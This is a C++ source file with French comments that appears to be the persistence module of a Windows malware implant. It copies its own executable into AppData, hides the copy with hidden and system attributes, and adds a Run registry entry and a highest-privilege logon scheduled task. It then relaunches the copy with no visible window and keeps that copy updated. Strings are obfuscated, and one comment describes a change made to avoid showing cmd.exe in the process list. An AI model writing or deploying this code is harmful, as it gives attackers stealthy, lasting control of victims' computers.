// util/persist.cpp
#include "persist.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <filesystem>
#include <fstream>
#include <vector>

#pragma comment(lib, "crypt32.lib")

namespace fs = std::filesystem;

namespace persist {

// ── Chemin de la copie persistée ─────────────────────────────────────────────
static fs::path get_dst(const std::string& name) {
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    return fs::path(appdata) / (name + XS(".exe"));
}

// ── Hash SHA-256 d'un fichier via WinCrypt ────────────────────────────────────
static std::vector<uint8_t> sha256_file(const fs::path& p) {
    std::ifstream f(p, std::ios::binary);
    if (!f) return {};
    std::vector<uint8_t> data(
        std::istreambuf_iterator<char>(f),
        std::istreambuf_iterator<char>());

    HCRYPTPROV  prov = 0;
    HCRYPTHASH  hash = 0;
    std::vector<uint8_t> result;

    if (!CryptAcquireContextA(&prov, nullptr, nullptr,
                               PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
        return {};
    if (!CryptCreateHash(prov, CALG_SHA_256, 0, 0, &hash)) {
        CryptReleaseContext(prov, 0); return {};
    }
    if (CryptHashData(hash, data.data(),
                      static_cast<DWORD>(data.size()), 0)) {
        DWORD sz = 32;
        result.resize(sz);
        if (!CryptGetHashParam(hash, HP_HASHVAL, result.data(), &sz, 0))
            result.clear();
    }
    CryptDestroyHash(hash);
    CryptReleaseContext(prov, 0);
    return result;
}

// ── Registre Run ──────────────────────────────────────────────────────────────
bool add_registry_run(const std::string& name,
                       const std::string& exe_path) {
    HKEY hk;
    std::string key =
        XS("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    if (RegOpenKeyExA(HKEY_CURRENT_USER, key.c_str(),
                      0, KEY_SET_VALUE, &hk) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExA(
                  hk, name.c_str(), 0, REG_SZ,
                  reinterpret_cast<const BYTE*>(exe_path.c_str()),
                  static_cast<DWORD>(exe_path.size() + 1))
              == ERROR_SUCCESS;
    RegCloseKey(hk);
    return ok;
}

// ── Copie dans AppData + relance + exit ───────────────────────────────────────
bool install_to_appdata(const std::string& name) {
    char self_path[MAX_PATH];
    GetModuleFileNameA(nullptr, self_path, MAX_PATH);
    fs::path self = self_path;
    fs::path dst  = get_dst(name);

    // Déjà en place
    std::error_code ec;
    if (fs::equivalent(self, dst, ec)) return true;

    // Copie
    fs::copy_file(self, dst,
                  fs::copy_options::overwrite_existing, ec);
    if (ec) return false;

    // Attributs cachés + système
    SetFileAttributesA(dst.string().c_str(),
                       FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    // Persistence registre depuis la copie
    add_registry_run(name, dst.string());

    // Relance depuis AppData et exit
    STARTUPINFOA si{}; si.cb = sizeof(si);
    si.dwFlags     = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    std::string cmd = dst.string();
    if (CreateProcessA(nullptr, cmd.data(), nullptr, nullptr,
                       FALSE, 0, nullptr, nullptr, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    ExitProcess(0);
}

// ── Task scheduler ────────────────────────────────────────────────────────────
bool add_scheduled_task(const std::string& task_name,
                         const std::string& exe_path) {
    // ORIGINAL : system() — visible dans process list, crée cmd.exe
    // FIX : ShellExecuteA avec schtasks directement, SW_HIDE
    std::string args =
        XS("/create /tn \"") + task_name +
        XS("\" /tr \"")      + exe_path  +
        XS("\" /sc ONLOGON /rl HIGHEST /f");

    SHELLEXECUTEINFOA sei{};
    sei.cbSize      = sizeof(sei);
    sei.fMask       = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_NO_CONSOLE;
    sei.lpVerb      = XS("open");
    sei.lpFile      = XS("schtasks.exe");
    sei.lpParameters= args.c_str();
    sei.nShow       = SW_HIDE;

    if (!ShellExecuteExA(&sei)) return false;
    if (sei.hProcess) {
        WaitForSingleObject(sei.hProcess, 5000);
        DWORD code = 1;
        GetExitCodeProcess(sei.hProcess, &code);
        CloseHandle(sei.hProcess);
        return code == 0;
    }
    return true;
}

// ── is_installed ──────────────────────────────────────────────────────────────
bool is_installed(const std::string& name) {
    HKEY hk;
    std::string key =
        XS("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    if (RegOpenKeyExA(HKEY_CURRENT_USER, key.c_str(),
                      0, KEY_READ, &hk) != ERROR_SUCCESS)
        return false;
    DWORD type, size = 0;
    bool found = RegQueryValueExA(hk, name.c_str(),
                                  nullptr, &type,
                                  nullptr, &size) == ERROR_SUCCESS;
    RegCloseKey(hk);
    // Vérifie aussi que le fichier existe encore
    if (found) {
        std::error_code ec;
        found = fs::exists(get_dst(name), ec);
    }
    return found;
}

// ── hash_matches — vérifie si la copie persistée = binaire actuel ─────────────
bool hash_matches(const std::string& name) {
    char self_path[MAX_PATH];
    GetModuleFileNameA(nullptr, self_path, MAX_PATH);
    auto h1 = sha256_file(self_path);
    auto h2 = sha256_file(get_dst(name));
    if (h1.empty() || h2.empty()) return false;
    return h1 == h2;
}

// ── update — remplace la copie persistée par le binaire actuel ────────────────
bool update(const std::string& name) {
    char self_path[MAX_PATH];
    GetModuleFileNameA(nullptr, self_path, MAX_PATH);
    fs::path dst = get_dst(name);
    std::error_code ec;

    // Renomme l'ancien en .bak puis copie
    fs::path bak = dst;
    bak.replace_extension(XS(".bak"));
    fs::rename(dst, bak, ec);

    fs::copy_file(self_path, dst,
                  fs::copy_options::overwrite_existing, ec);
    if (ec) {
        // Rollback
        fs::rename(bak, dst, ec);
        return false;
    }

    SetFileAttributesA(dst.string().c_str(),
                       FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    fs::remove(bak, ec);
    return true;
}

} // namespace persist